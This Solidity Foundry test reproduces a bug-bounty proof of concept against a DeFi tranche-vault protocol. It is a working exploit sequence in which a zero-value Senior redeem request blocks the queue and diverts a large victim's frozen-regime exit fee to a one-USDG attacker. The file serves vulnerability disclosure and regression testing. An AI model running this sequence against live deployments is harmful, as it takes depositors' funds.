// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

// Local port of the fork PoC from Immunefi report #99756. The submission forks the deployed Arbitrum Sepolia
// release; a fork cannot be replayed against a source patch, so this version deploys the snapshot source through
// the in-tree BasePerpTest fixture with the same seed-only pool (1 USDG Senior seed, 1 USDG Junior seed). The
// attack sequence, timestamps and assertions are the submission's; see README.md for the exact differences.
import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {ICfdEngineTypes} from "@plether/perps/interfaces/ICfdEngineTypes.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {console2} from "forge-std/console2.sol";

contract PocTest is BasePerpTest {

    uint256 private constant START_TIME = 1_793_620_800; // Monday 2026-11-02 12:00 UTC.
    uint256 private constant FREEZE_START = 1_794_002_400; // Friday 2026-11-06 22:00 UTC, 17:00 New York.
    // Requests made inside the final five minutes before an hour roll into the following epoch.
    uint256 private constant FIRST_REQUEST_TIME = FREEZE_START - 2 hours - 5 minutes - 1;
    uint256 private constant SECOND_REQUEST_TIME = FREEZE_START - 1 hours - 5 minutes - 1;
    uint256 private constant LIVE_REOPEN = 1_794_178_800; // Sunday 2026-11-08 23:00 UTC, past FAD lag.

    uint256 private constant VICTIM_CAPITAL = 100_000_000e6;
    uint256 private constant JUNIOR_ATTACK_CAPITAL = 1e6;
    uint256 private constant SENIOR_ATTACK_CAPITAL = 1e6;

    address private constant VICTIM = address(0xB771C);
    address private constant ATTACKER = address(0xA771C);
    address private constant SENIOR_ATTACKER = address(0x5E710);
    address private constant SENIOR_DUST = address(0xD057);
    address private constant KEEPER = address(0xB0B0);

    function _initialJuniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure override returns (uint256) {
        return 1e6;
    }

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    struct Stage {
        uint256 seniorHead;
        uint256 victimHead;
        uint256 attackerDepositHead;
        uint256 victimShares;
    }

    struct Outcome {
        uint256 victimCash;
        uint256 attackerJuniorCash;
        uint256 attackerSeniorCash;
        uint256 liveVictimQuote;
    }

    function setUp() public override {
        super.setUp();
        assertTrue(pool.isTradingActive(), "deployed release is activated");
        assertEq(pool.seniorPrincipal(), 1e6, "release Senior seed only");
        assertEq(pool.juniorPrincipal(), 1e6, "release Junior seed only");
        assertEq(pool.juniorFrozenLpFeeBps(), 75, "release Junior frozen fee");
        assertFalse(pool.lpEpochSettlementPaused(), "LP settlement is live");
        ICfdEngineTypes.TerminalNavSnapshot memory nav = engine.terminalNavSnapshot();
        assertFalse(nav.hasOpenPositions, "public Pool route needs no Router mark");

        _advanceTo(START_TIME);
        settlementToken.mint(VICTIM, VICTIM_CAPITAL);
        settlementToken.mint(ATTACKER, JUNIOR_ATTACK_CAPITAL);
        settlementToken.mint(SENIOR_ATTACKER, SENIOR_ATTACK_CAPITAL);
        _fund(VICTIM, juniorVault, VICTIM_CAPITAL);
        _fund(SENIOR_ATTACKER, seniorVault, SENIOR_ATTACK_CAPITAL);

        uint256 unlock = seniorVault.lastDepositTime(SENIOR_ATTACKER) + seniorVault.DEPOSIT_COOLDOWN();
        if (block.timestamp < unlock) {
            _advanceTo(unlock);
        }
        vm.prank(SENIOR_ATTACKER);
        seniorVault.transfer(SENIOR_DUST, 1);
        assertEq(seniorVault.balanceOf(SENIOR_DUST), 1);
    }

    function test_zero_value_senior_head_defers_junior_exit_Finding10_ZeroSeniorDustHeadTransfersVictimFrozenFeeToAttacker() public {
        Stage memory stage = _stage();
        uint256 checkpoint = vm.snapshotState();
        Outcome memory delayed = _play(stage, true, false);
        assertTrue(vm.revertToState(checkpoint), "restore identical deployed state and LP requests");
        Outcome memory control = _play(stage, false, false);
        assertTrue(vm.revertToState(checkpoint), "restore again for a live rescue control");
        Outcome memory rescued = _play(stage, true, true);

        uint256 victimLoss = control.victimCash - delayed.victimCash;
        uint256 attackerExtra = delayed.attackerJuniorCash - control.attackerJuniorCash;
        uint256 attackerNet =
            delayed.attackerJuniorCash + delayed.attackerSeniorCash - JUNIOR_ATTACK_CAPITAL - SENIOR_ATTACK_CAPITAL;
        assertEq(delayed.attackerSeniorCash, control.attackerSeniorCash, "Senior claim is unchanged by dust");
        assertEq(control.victimCash, delayed.liveVictimQuote, "the dust alone defers the live victim quote");
        assertEq(rescued.victimCash, control.victimCash, "a second live pass eliminates victim loss");
        assertGt(victimLoss, 740_000e6, "victim loses nearly the 75 bps frozen fee");
        assertGt(attackerExtra, 300_000e6, "one-USDG Junior entrant captures material cash");
        assertGt(attackerNet, 300_000e6, "profit remains after both USDG principals are returned");

        // The live fork's Junior seed has borne Senior coupon before these deposits.
        // One USDG mints slightly more shares for the attacker than the seed holds,
        // making its fee share slightly greater than one half; this is not a second fee source.
        console2.log("controlVictimCash", control.victimCash);
        console2.log("delayedVictimCash", delayed.victimCash);
        console2.log("victimCashLoss", victimLoss);
        console2.log("controlAttackerJuniorCash", control.attackerJuniorCash);
        console2.log("delayedAttackerJuniorCash", delayed.attackerJuniorCash);
        console2.log("attackerExtraJuniorCash", attackerExtra);
        console2.log("attackerSeniorCash", delayed.attackerSeniorCash);
        console2.log("attackerNetAfterBothPrincipals", attackerNet);
        console2.log("rescuedVictimCash", rescued.victimCash);
    }

    function _stage() private returns (Stage memory stage) {
        _advanceTo(FIRST_REQUEST_TIME);
        uint256 seniorShares = seniorVault.balanceOf(SENIOR_ATTACKER);
        vm.prank(SENIOR_ATTACKER);
        stage.seniorHead = seniorVault.requestRedeem(seniorShares, SENIOR_ATTACKER, SENIOR_ATTACKER);
        assertEq(pool.lpEpochStart(stage.seniorHead), FREEZE_START - 2 hours, "payable Senior matures first");

        // The victim appears only in the later epoch, alongside the attacker's Senior dust request.
        _advanceTo(SECOND_REQUEST_TIME);
        stage.victimShares = juniorVault.balanceOf(VICTIM);
        vm.prank(VICTIM);
        stage.victimHead = juniorVault.requestRedeem(stage.victimShares, VICTIM, VICTIM);
        vm.startPrank(ATTACKER);
        settlementToken.approve(address(juniorVault), JUNIOR_ATTACK_CAPITAL);
        stage.attackerDepositHead = juniorVault.requestDeposit(JUNIOR_ATTACK_CAPITAL, ATTACKER, ATTACKER);
        vm.stopPrank();
        assertEq(stage.victimHead, stage.attackerDepositHead, "victim exit and attacker entry mature together");
        assertEq(pool.lpEpochStart(stage.victimHead), FREEZE_START - 1 hours);
    }

    function _play(
        Stage memory stage,
        bool queueDust,
        bool secondLivePass
    ) private returns (Outcome memory outcome) {
        uint256 dustHead;
        if (queueDust) {
            vm.prank(SENIOR_DUST);
            dustHead = seniorVault.requestRedeem(1, SENIOR_DUST, SENIOR_DUST);
            assertGt(dustHead, stage.seniorHead, "payable Senior head is one epoch earlier");
            assertEq(dustHead, stage.victimHead, "dust and victim mature in the same later hour");
            assertEq(seniorVault.estimateRedeemAssets(1), 0, "Senior dust has zero USDG quote");
        }

        _advanceTo(FREEZE_START - 1);
        assertFalse(engine.isOracleFrozen(), "first settlement is still live");
        if (queueDust) {
            assertEq(seniorVault.estimateRedeemAssets(1), 0, "dust is still zero at live settlement");
        }
        IHousePool.LpEpochSettlementResult memory first = _settle();
        assertGt(first.seniorFundedAssets, 0, "attacker's payable Senior head funds");
        assertEq(first.juniorDepositAssets, JUNIOR_ATTACK_CAPITAL, "attacker Junior entry activates");
        uint256 attackerShares = _claimDeposit(ATTACKER, juniorVault, stage.attackerDepositHead);
        assertGt(
            attackerShares,
            juniorVault.balanceOf(juniorVault.seedReceiver()),
            "pre-existing coupon makes one-USDG entrant slightly larger than seed"
        );
        uint256 seniorFunded = seniorVault.claimableRedeemRequest(stage.seniorHead, SENIOR_ATTACKER);
        uint256 seniorBalanceBefore = settlementToken.balanceOf(SENIOR_ATTACKER);
        vm.prank(SENIOR_ATTACKER);
        outcome.attackerSeniorCash =
            seniorVault.claimRedeem(stage.seniorHead, seniorFunded, SENIOR_ATTACKER, SENIOR_ATTACKER);
        assertEq(
            settlementToken.balanceOf(SENIOR_ATTACKER) - seniorBalanceBefore,
            outcome.attackerSeniorCash,
            "actual Senior USDG received"
        );

        if (queueDust) {
            assertTrue(first.seniorBacklog, "the worthless Senior head remains queued");
            assertTrue(first.juniorBacklog, "the victim is skipped despite available cash");
            assertEq(first.seniorProcessedEpochs, 1, "one Senior epoch processed, below the 16-epoch cap");
            (uint256 pendingHead, uint256 pendingShares) = seniorVault.getMaturedRedeemHead(first.cutoffEpoch);
            assertEq(pendingHead, dustHead, "the zero-value Senior head remains first");
            assertEq(pendingShares, 1, "the one-share head remains unprocessed");
            assertEq(seniorVault.estimateRedeemAssets(1), 0, "dust remains worthless after Senior burn");
            assertEq(first.juniorFundedShares, 0);
            outcome.liveVictimQuote = juniorVault.estimateRedeemAssets(stage.victimShares);
            if (secondLivePass) {
                IHousePool.LpEpochSettlementResult memory second = _settle();
                assertEq(second.juniorFundedShares, stage.victimShares, "live rescue funds victim");
            } else {
                // Keep the one-second boundary step explicit on an Arbitrum fork.
                vm.warp(FREEZE_START);
                vm.roll(block.number + 1);
                assertTrue(engine.isOracleFrozen(), "second settlement enters frozen regime");
                IHousePool.LpEpochSettlementResult memory second = _settle();
                assertEq(second.juniorFundedShares, stage.victimShares, "frozen pass funds victim");
            }
            assertEq(seniorVault.refundableRedeemRequest(dustHead, SENIOR_DUST), 1);
        } else {
            assertFalse(first.seniorBacklog, "no dust leaves Senior queue empty");
            assertEq(first.juniorFundedShares, stage.victimShares, "no-dust control pays victim live");
        }

        uint256 fundedVictim = juniorVault.claimableRedeemRequest(stage.victimHead, VICTIM);
        uint256 victimBalanceBefore = settlementToken.balanceOf(VICTIM);
        vm.prank(VICTIM);
        outcome.victimCash = juniorVault.claimRedeem(stage.victimHead, fundedVictim, VICTIM, VICTIM);
        assertEq(settlementToken.balanceOf(VICTIM) - victimBalanceBefore, outcome.victimCash, "actual victim USDG received");

        _advanceTo(LIVE_REOPEN);
        assertFalse(engine.isOracleFrozen(), "FX market has reopened");
        vm.prank(ATTACKER);
        uint256 attackerExit = juniorVault.requestRedeem(attackerShares, ATTACKER, ATTACKER);
        _advanceTo(pool.lpEpochStart(attackerExit));
        IHousePool.LpEpochSettlementResult memory finalPass = _settle();
        assertEq(finalPass.juniorFundedShares, attackerShares, "attacker fully exits");
        uint256 fundedAttacker = juniorVault.claimableRedeemRequest(attackerExit, ATTACKER);
        vm.prank(ATTACKER);
        outcome.attackerJuniorCash = juniorVault.claimRedeem(attackerExit, fundedAttacker, ATTACKER, ATTACKER);
        assertEq(settlementToken.balanceOf(ATTACKER), outcome.attackerJuniorCash, "actual attacker USDG received");
    }

    function _fund(
        address lp,
        TrancheVault vault,
        uint256 assets
    ) private {
        vm.startPrank(lp);
        settlementToken.approve(address(vault), assets);
        uint256 id = vault.requestDeposit(assets, lp, lp);
        vm.stopPrank();
        _advanceTo(pool.lpEpochStart(id));
        _settle();
        assertEq(vault.claimableDepositRequest(id, lp), assets);
        _claimDeposit(lp, vault, id);
    }

    function _claimDeposit(
        address lp,
        TrancheVault vault,
        uint256 id
    ) private returns (uint256 shares) {
        uint256 assets = vault.claimableDepositRequest(id, lp);
        vm.prank(lp);
        shares = vault.claimDeposit(id, assets, lp, lp);
    }

    function _settle() private returns (IHousePool.LpEpochSettlementResult memory result) {
        vm.prank(KEEPER);
        result = pool.settleLpEpoch(0, 0);
    }

    function _advanceTo(
        uint256 timestamp
    ) private {
        vm.warp(timestamp);
        vm.roll(block.number + 1);
    }

}
